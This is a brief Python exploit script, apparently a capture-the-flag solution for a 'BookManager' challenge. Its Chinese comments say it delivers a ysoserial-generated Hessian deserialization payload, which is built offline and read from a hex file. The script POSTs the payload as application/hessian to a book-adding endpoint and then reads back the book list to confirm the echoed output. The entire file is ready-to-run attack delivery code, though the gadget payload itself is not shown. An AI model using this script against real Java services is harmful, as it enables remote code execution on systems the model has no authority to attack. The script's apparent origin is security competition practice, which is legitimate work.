#!/usr/bin/env python3
# BookManager：Hessian 反序列化打点（需先离线用 ysoserial 生成 payload）
# 生成器见 WP 中的 XStringToGeter（Java），这里只做投递与回显验证
import sys

import requests

BASE = sys.argv[1] if len(sys.argv) > 1 else 'http://127.0.0.1:8080'
HEX = sys.argv[2] if len(sys.argv) > 2 else 'payload.hex'

body = bytes.fromhex(open(HEX).read().strip())

r = requests.post(BASE + '/api/rest/book/addBook',
                  headers={'Content-Type': 'application/hessian'},
                  data=body, timeout=10)
print('[addBook]', r.status_code, r.text[:300])

r = requests.get(BASE + '/api/rest/book/getAllBooks', timeout=10)
print('[getAllBooks]', r.status_code, r.text[:2000])
